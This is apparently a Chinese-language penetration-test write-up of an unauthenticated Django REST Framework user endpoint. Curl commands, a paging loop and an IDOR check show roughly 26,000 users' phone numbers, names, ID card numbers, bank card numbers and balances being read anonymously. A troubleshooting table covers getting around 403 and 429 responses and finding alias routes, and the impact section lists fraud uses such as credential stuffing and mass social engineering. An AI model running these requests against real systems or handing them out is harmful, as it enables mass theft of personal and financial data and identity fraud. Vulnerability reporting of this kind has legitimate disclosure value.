# Django DRF 用户接口未授权全量导出：手机号 / 姓名 / 身份证 / 银行卡 / 余额

## 1. 前置

- **零账号、零 Cookie、零 Authorization**，公网直连即可。
- 目标为 Django REST Framework 风格分页（响应体 `count / next / previous / results`，20 条/页）。
- 只做 GET 读取，不写、不删、不登录。

## 2. 主入口：`GET /api/v1/user/detail/`

```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --max-time 20 -A "$UA" "$T/api/v1/user/detail/?page=1" -o p1.json
#  → HTTP 200 / content-type: application/json
```

响应（字段值已脱敏，仅保留结构）：

```json
{
  "count": 26486,
  "next": "https://<target>/api/v1/user/detail/?page=2",
  "previous": null,
  "results": [
    {"id": 1, "phone_number": "<11位手机号>", "real_name": "", "id_card": null,
     "bank_card_number": null, "balance": "0.000"},
    {"id": 3, "phone_number": "<11位手机号>", "real_name": "<姓名>",
     "id_card": "<18位身份证>", "bank_card_number": "<16-19位卡号>"}
  ]
}
```

**判据**：`count` 为大整数、`results[].phone_number` 非空、`id_card` / `bank_card_number` 字段存在且部分条目有值 ⇒ 全量用户库未授权可读。

## 3. 证明整库可拖（不要真拖）

翻页采样，确认首末页一致、id 连续覆盖：

```bash
for p in 1 100 500 1000 1325; do
  curl -sk --max-time 20 -A "$UA" "$T/api/v1/user/detail/?page=$p" -o "page_$p.json"
  echo "== page $p =="; head -c 200 "page_$p.json"; echo
done
```

实测结果：

| page | 结果 |
|---|---|
| 1 | 200，`count=26486`，`next=?page=2`，20 条 |
| 100 / 500 / 1000 | 200，各 20 条，每页 `id_card` + `bank_card_number` 命中 13~20 条 |
| 1325（末页） | 200，`count=26486`，`next=null`，6 条 |

⇒ id 覆盖 1→26484，整库可匿名分页读取，**不是只有几条测试数据**。

## 4. 单条 IDOR：`GET /api/v1/user/detail/{id}/`

```bash
curl -sk -A "$UA" "$T/api/v1/user/detail/8/" -o one.json
#  → 200
# {"id":8,"phone_number":"<手机号>","real_name":"<姓名>","id_card":"<身份证>",
#  "bank_card_number":"<卡号>","balances":[{"type":"快手余额","amount":443258960.0}]}
```

判据：未带任何凭据返回单用户完整记录（含资产余额数组）⇒ 缺归属校验的 IDOR。

## 5. 别名路由交叉验证（证明是路由级缺失，不是单点疏忽）

```bash
curl -sk -A "$UA" "$T/api/v1/user/userInfo/1/" -o alias1.json
curl -sk -A "$UA" "$T/api/v1/user/userInfo/8/" -o alias8.json
```

实测两者均 200，返回与 `detail/{id}/` 同一用户记录（含 `nick_name`、`invitation_code`、`roles`）。

**意义**：同一数据面暴露了两个路由前缀（`detail` 与 `userInfo`），说明鉴权是「按路由逐条挂」而漏了整族，修复需覆盖所有别名而不是补一个。

另：`id=2` 记录 `phone_number=<手机号>`、`roles=["管理员"]` —— 连角色位都明文可见。

## 6. 影响与边界

- **已实证**：26486 条用户记录的手机号、真实姓名、身份证号、银行卡号、余额/期权份额可被匿名分页读取；单 id 可定点读取任意用户。
- **可直接用于**：撞库与实名校验、银行卡四要素关联、批量社工、内部人员（管理员）定位。
- **未取得**：后台登录态、写入能力、资金操作 —— 本轮止于只读数据面，不做任何写操作。
- 定性 critical 的理由是 PII 规模与字段敏感度（身份证 + 银行卡 + 手机号三元组），而非系统控制权。

## 7. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 401 / 403 | 目标已收紧或打到了受保护的网关；换 `/api/v1/user/userInfo/` 别名复核 |
| 200 但返回 HTML 大页面 | 打到 SPA 兜底；确认 `content-type: application/json` 且 body 以 `{` 开头 |
| `count` 有但 `results` 空 | 分页参数名不是 `page`，试 `page_num` / `offset` / `limit` |
| 单条 `/detail/8/` 404 | id 不存在或路由是 `detail?id=`；先用列表页取真实 id |
| 翻到某页开始 429 | 有频率限制；降低采样页数、串行 ≥2s，禁止全量拖库 |
| 数据像是测试数据 | 看末页 `next=null` 与 id 覆盖范围，并抽样多页统计 `id_card` 命中率 |

## 8. 检索词

Django、DRF、djangorestframework、/api/v1/user/detail、userInfo、count、results、分页、全量导出、PII、身份证、id_card、bank_card_number、phone_number、real_name、balances、IDOR、未授权、data dump、26486